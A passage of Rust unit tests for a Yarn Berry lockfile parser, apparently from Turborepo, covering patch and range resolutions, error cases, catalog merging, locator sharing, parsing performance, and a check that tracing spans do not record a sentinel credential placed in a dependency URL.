            .expect("pruning a workspace with an extension dependency should succeed");

        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        let patch_key = encoded
            .lines()
            .find(|line| line.starts_with("\"typescript@patch:"))
            .unwrap_or_else(|| panic!("pruned lockfile should keep the patch entry: {encoded}"));
        assert!(
            patch_key.contains("typescript@patch:typescript@npm%3A6.0.3"),
            "patch entry should keep the descriptor the workspace reached: {encoded}"
        );
        assert!(
            patch_key.contains("typescript@patch:typescript@npm%3A^6"),
            "patch entry should keep the descriptor for the range the extension added: {encoded}"
        );
    }

    #[test]
    fn test_prune_with_semver_range_resolution() {
        // Regression test for https://github.com/vercel/turborepo/issues/15144
        // A `resolutions` entry may be any npm SemVer range. Yarn records such
        // an entry under the npm protocol (`braces@npm:>=3.0.3`), so resolving
        // the override must produce the same descriptor instead of
        // `braces@>=3.0.3`, which matches no lockfile entry.
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"braces@npm:>=3.0.3":
  version: 3.0.3
  resolution: "braces@npm:3.0.3"
  dependencies:
    fill-range: "npm:^7.1.1"
  checksum: 10c0/7c6dfd30c338d2997ba77500539227b9d1f85e388a5f43220865201e407e076783d0881f2d297b9f80951b4c957fcf0b51c1d2d24227631643c3f7c284b0aa04
  languageName: node
  linkType: hard

"fill-range@npm:^7.1.1":
  version: 7.1.1
  resolution: "fill-range@npm:7.1.1"
  dependencies:
    to-regex-range: "npm:^5.0.1"
  checksum: 10c0/b75b691bbe065472f38824f694c2f7449d7f5004aa950426a2c28f0306c60db9b880c0b0e4ed819997ffb882d1da02cfcfc819bddc94d71627f5269682edf018
  languageName: node
  linkType: hard

"to-regex-range@npm:^5.0.1":
  version: 5.0.1
  resolution: "to-regex-range@npm:5.0.1"
  dependencies:
    is-number: "npm:^7.0.0"
  checksum: 10c0/487988b0a19c654ff3e1961b87f471702e708fa8a8dd02a298ef16da7206692e8552a0250e8b3e8759270f62e9d8314616f6da274734d3b558b1fc7b7724e892
  languageName: node
  linkType: hard

"is-number@npm:^7.0.0":
  version: 7.0.0
  resolution: "is-number@npm:7.0.0"
  checksum: 10c0/b4686d0d3053146095ccd45346461bc8e53b80aeb7671cc52a4de02dbbf7dc0d1d2a986e2fe4ae206984b4d34ef37e8b795ebc4f4295c978373e6575e295d811
  languageName: node
  linkType: hard

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"web@workspace:apps/web":
  version: 0.0.0-use.local
  resolution: "web@workspace:apps/web"
  dependencies:
    braces: "npm:^3.0.2"
  languageName: unknown
  linkType: soft
"#;

        let resolutions: HashMap<String, String> =
            HashMap::from([("braces".to_string(), ">=3.0.3".to_string())]);
        let manifest = BerryManifest::with_resolutions(resolutions);
        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, Some(manifest)).unwrap();

        let resolved = lockfile
            .resolve_package("apps/web", "braces", "npm:^3.0.2")
            .unwrap()
            .expect("braces should resolve through the range resolution");
        assert_eq!(resolved.key, "braces@npm:3.0.3");
        assert_eq!(resolved.version, "3.0.3");

        let subgraph = lockfile
            .subgraph(
                &["apps/web".to_string()],
                &[
                    "braces@npm:3.0.3".to_string(),
                    "fill-range@npm:7.1.1".to_string(),
                    "to-regex-range@npm:5.0.1".to_string(),
                    "is-number@npm:7.0.0".to_string(),
                ],
            )
            .expect("pruning a workspace with a range resolution should succeed");
        let encoded = String::from_utf8(subgraph.encode().unwrap()).unwrap();
        for expected in [
            "braces@npm:>=3.0.3",
            "fill-range@npm:^7.1.1",
            "to-regex-range@npm:^5.0.1",
            "is-number@npm:^7.0.0",
        ] {
            assert!(
                encoded.contains(expected),
                "pruned lockfile should contain {expected}: {encoded}"
            );
        }
    }

    #[test]
    fn test_prune_with_missing_patch_descriptor_returns_error() {
        let yaml = r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"lodash@npm:4.17.21":
  version: 4.17.21
  resolution: "lodash@npm:4.17.21"
  checksum: abc123
  languageName: node
  linkType: hard

"lodash@patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash.patch::locator=root%40workspace%3A.":
  version: 4.17.21
  resolution: "lodash@patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash.patch::version=4.17.21&hash=abc123&locator=root%40workspace%3A."
  checksum: def456
  languageName: node
  linkType: hard
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();
        let pruned = lockfile
            .subgraph(&[], &["lodash@npm:4.17.21".to_string()])
            .unwrap();

        let err = pruned
            .subgraph(&[], &["lodash@npm:4.17.21".to_string()])
            .unwrap_err();
        assert!(matches!(err, Error::MissingDescriptorsForPatchLocator(_)));
    }

    #[test]
    fn test_prune_with_malformed_patch_descriptor_returns_error() {
        let yaml = r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"lodash@npm:4.17.21":
  version: 4.17.21
  resolution: "lodash@npm:4.17.21"
  checksum: abc123
  languageName: node
  linkType: hard

"lodash@npm:not-a-patch-descriptor":
  version: 4.17.21
  resolution: "lodash@patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash.patch::version=4.17.21&hash=abc123&locator=root%40workspace%3A."
  checksum: def456
  languageName: node
  linkType: hard
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();

        let err = lockfile
            .subgraph(&[], &["lodash@npm:4.17.21".to_string()])
            .unwrap_err();
        assert!(matches!(err, Error::InvalidPatchDescriptor { .. }));
    }

    #[test]
    fn test_all_dependencies_with_invalid_descriptor_returns_error() {
        let yaml = r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  languageName: unknown
  linkType: soft
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let mut lockfile = BerryLockfile::new(data, None).unwrap();
        let locator = Locator::try_from("a@workspace:packages/a")
            .unwrap()
            .as_owned();
        let package = lockfile.locator_package.get_mut(&locator).unwrap();
        package.dependencies = Some(Map::from([(
            "bad/name".to_string(),
            "npm:^1.0.0".to_string(),
        )]));

        let err = lockfile
            .all_dependencies("a@workspace:packages/a")
            .unwrap_err();
        assert!(matches!(err, crate::Error::Berry(Error::Identifiers(_))));
    }

    #[test]
    fn test_berry_manifest_into_parts_merges_correctly() {
        let mut default_catalog = Map::new();
        default_catalog.insert("lodash".to_string(), "^4.17.21".to_string());

        let mut react_catalog = Map::new();
        react_catalog.insert("react".to_string(), "^18.2.0".to_string());

        let mut named_catalogs = Map::new();
        named_catalogs.insert("react18".to_string(), react_catalog);

        let manifest = BerryManifest {
            resolutions: None,
            catalog: Some(default_catalog),
            catalogs: Some(named_catalogs),
            package_extensions: None,
        };

        let (overrides, all_catalogs, package_extensions) = manifest.into_parts().unwrap();
        assert!(package_extensions.is_empty());

        // No resolutions, so overrides should be empty
        assert!(overrides.is_empty());

        // Should have both default and named
        assert_eq!(all_catalogs.len(), 2);
        assert!(all_catalogs.contains_key("default"));
        assert!(all_catalogs.contains_key("react18"));

        assert_eq!(
            all_catalogs.get("default").and_then(|c| c.get("lodash")),
            Some(&"^4.17.21".to_string())
        );
        assert_eq!(
            all_catalogs.get("react18").and_then(|c| c.get("react")),
            Some(&"^18.2.0".to_string())
        );
    }

    #[test]
    fn test_merged_descriptors_share_locator_allocation() {
        let descriptor_count = 1_024;
        let key = (0..descriptor_count)
            .map(|i| format!("pkg@npm:^1.0.{i}"))
            .collect::<Vec<_>>()
            .join(", ");
        let long_ref = "x".repeat(64 * 1024);
        let expected_key = format!("pkg@npm:1.0.0-{long_ref}");
        let yaml = format!(
            r#"__metadata:
  version: 8
  cacheKey: 10c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  dependencies:
    pkg: "npm:^1.0.0"
  languageName: unknown
  linkType: soft

"{key}":
  version: 1.0.0
  resolution: "{expected_key}"
  languageName: node
  linkType: hard
"#
        );

        let lockfile = BerryLockfile::load(yaml.as_bytes(), None).unwrap();

        let (package_locator, _) = lockfile
            .locator_package
            .get_key_value(&Locator::try_from(expected_key.as_str()).unwrap())
            .expect("merged package locator must be present");

        let mut shared_count = 0usize;
        for locator in lockfile.resolutions.values() {
            if locator.as_ref() == package_locator.as_ref() {
                assert!(
                    Arc::ptr_eq(locator, package_locator),
                    "merged descriptors must share one locator allocation"
                );
                shared_count += 1;
            }
        }
        assert_eq!(shared_count, descriptor_count);

        let resolved = lockfile
            .resolve_package(".", "pkg", "npm:^1.0.0")
            .unwrap()
            .expect("merged descriptor must resolve");
        assert_eq!(resolved.key, expected_key);
        assert_eq!(resolved.version, "1.0.0");

        let encoded = String::from_utf8(lockfile.encode().unwrap()).unwrap();
        assert!(encoded.contains("pkg@npm:^1.0.0"));
        assert!(encoded.contains(&format!("pkg@npm:^1.0.{}", descriptor_count - 1)));
    }

    #[test]
    fn test_merged_link_descriptors_share_parent_locator() {
        let descriptor_count = 64;
        let key = (0..descriptor_count)
            .map(|i| format!("local-lib@link:./vendor/dir{i}"))
            .collect::<Vec<_>>()
            .join(", ");
        let long_path = "a".repeat(16 * 1024);
        let parent_key = format!("a@workspace:packages/{long_path}");
        let resolution =
            format!("local-lib@link:./vendor/dir0::locator=a%40workspace%3Apackages%2F{long_path}");
        let yaml = format!(
            r#"__metadata:
  version: 8
  cacheKey: 10c0

"{parent_key}":
  version: 0.0.0-use.local
  resolution: "{parent_key}"
  dependencies:
    local-lib: "link:./vendor/dir63"
  languageName: unknown
  linkType: soft

"{key}":
  version: 0.0.0-use.local
  resolution: "{resolution}"
  languageName: node
  linkType: soft
"#
        );

        let lockfile = BerryLockfile::load(yaml.as_bytes(), None).unwrap();

        let (workspace_locator, _) = lockfile
            .locator_package
            .get_key_value(&Locator::try_from(parent_key.as_str()).unwrap())
            .expect("workspace locator must be present");

        assert_eq!(lockfile.link_resolutions.len(), 1);
        let (stored_parent, aliases) = lockfile.link_resolutions.iter().next().unwrap();
        assert!(
            Arc::ptr_eq(stored_parent, workspace_locator),
            "link parent locator must share the interned workspace locator"
        );
        assert_eq!(aliases.len(), descriptor_count);

        let workspace_path = format!("packages/{long_path}");
        let resolved = lockfile
            .resolve_package(&workspace_path, "local-lib", "link:./vendor/dir63")
            .unwrap()
            .expect("merged link descriptor must resolve");
        assert_eq!(resolved.key, resolution);

        let pruned = lockfile.subgraph(&[workspace_path], &[]).unwrap();
        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        assert!(encoded.contains("local-lib@link:./vendor/dir63"));
    }

    #[test]
    fn test_duplicate_resolution_keeps_first_position_and_last_value() {
        let manifest: BerryManifest = serde_json::from_str(
            r#"{"resolutions":{"child":"1.0.0","root/child":"2.0.0","child":"3.0.0"}}"#,
        )
        .unwrap();

        let resolutions = manifest
            .resolutions
            .unwrap()
            .into_iter()
            .collect::<Vec<_>>();
        assert_eq!(
            resolutions,
            [
                ("child".to_string(), "3.0.0".to_string()),
                ("root/child".to_string(), "2.0.0".to_string()),
            ]
        );
    }

    #[test]
    fn test_many_distinct_resolutions_are_retained_in_order() {
        // Selectors are contributor-controlled, and deduplicating them by scanning
        // the entries already read is quadratic in their count. Reading this many
        // unused selectors took 44s before the entries were indexed and 0.2s
        // after, so the bound below leaves room for a slow machine while still
        // failing a return to the scan.
        const COUNT: usize = 100_000;
        let selectors = (0..COUNT)
            .map(|index| format!(r#""package-{index}":"{index}.0.0""#))
            .collect::<Vec<_>>()
            .join(",");
        let json = format!(r#"{{"resolutions":{{{selectors}}}}}"#);

        let started = std::time::Instant::now();
        let manifest: BerryManifest = serde_json::from_str(&json).unwrap();
        let elapsed = started.elapsed();

        let resolutions = manifest
            .resolutions
            .unwrap()
            .into_iter()
            .collect::<Vec<_>>();
        assert_eq!(resolutions.len(), COUNT);
        assert_eq!(
            resolutions[0],
            ("package-0".to_string(), "0.0.0".to_string())
        );
        assert_eq!(
            resolutions[COUNT - 1],
            (
                format!("package-{}", COUNT - 1),
                format!("{}.0.0", COUNT - 1),
            )
        );
        assert!(
            elapsed < std::time::Duration::from_secs(5),
            "reading {COUNT} distinct resolutions took {elapsed:?}"
        );
    }

    #[test]
    fn test_tracing_does_not_record_dependency_credentials() {
        use std::sync::{Arc, Mutex};

        struct CaptureFields<'a>(&'a mut Vec<String>);

        impl tracing::field::Visit for CaptureFields<'_> {
            fn record_debug(&mut self, field: &tracing::field::Field, value: &dyn std::fmt::Debug) {
                self.0.push(format!("{}={value:?}", field.name()));
            }

            fn record_str(&mut self, field: &tracing::field::Field, value: &str) {
                self.0.push(format!("{}={value}", field.name()));
            }
        }

        #[derive(Default)]
        struct CapturedSpans(Mutex<Vec<(String, Vec<String>)>>);

        struct CaptureSubscriber(Arc<CapturedSpans>);

        impl tracing::Subscriber for CaptureSubscriber {
            fn enabled(&self, _: &tracing::Metadata<'_>) -> bool {
                true
            }

            fn new_span(&self, span: &tracing::span::Attributes<'_>) -> tracing::span::Id {
                let mut fields = Vec::new();
                span.record(&mut CaptureFields(&mut fields));
                self.0
                    .0
                    .lock()
                    .unwrap()
                    .push((span.metadata().name().to_string(), fields));
                tracing::span::Id::from_u64(1)
            }

            fn record(&self, _: &tracing::span::Id, _: &tracing::span::Record<'_>) {}
            fn record_follows_from(&self, _: &tracing::span::Id, _: &tracing::span::Id) {}
            fn enter(&self, _: &tracing::span::Id) {}
            fn exit(&self, _: &tracing::span::Id) {}
            fn event(&self, _: &tracing::Event<'_>) {}
        }

        const SECRET: &str = "sentinel-berry-dependency-token";
        let credential_url = format!("https://user:{SECRET}@example.com/org/repo.git#abc123");
        let yaml = format!(
            r#"__metadata:
  version: 8
  cacheKey: 10c0

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  languageName: unknown
  linkType: soft

"secret-pkg@{credential_url}":
  version: 1.0.0
  resolution: "secret-pkg@{credential_url}"
  checksum: 10c0-abc123
  languageName: node
  linkType: hard
"#
        );
        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();

        let captured = Arc::new(CapturedSpans::default());
        let subscriber = CaptureSubscriber(Arc::clone(&captured));
        tracing::subscriber::with_default(subscriber, || {
            let resolved = lockfile
                .resolve_package("packages/a", "secret-pkg", &credential_url)
                .unwrap();
            assert!(resolved.is_some());
            let dependencies = lockfile
                .all_dependencies(&format!("secret-pkg@{credential_url}"))
                .unwrap();
            assert!(dependencies.is_some());
        });

        let spans = captured.0.lock().unwrap();
        for name in ["resolve_package", "all_dependencies"] {
            assert!(
                spans.iter().any(|(span, _)| span == name),
                "expected {name} span to be recorded"
            );
        }
        for (span, fields) in spans.iter() {
            for field in fields {
                assert!(
                    !field.contains(SECRET),
                    "{span} recorded a credential-bearing argument: {field}"
                );
            }
        }
    }
}
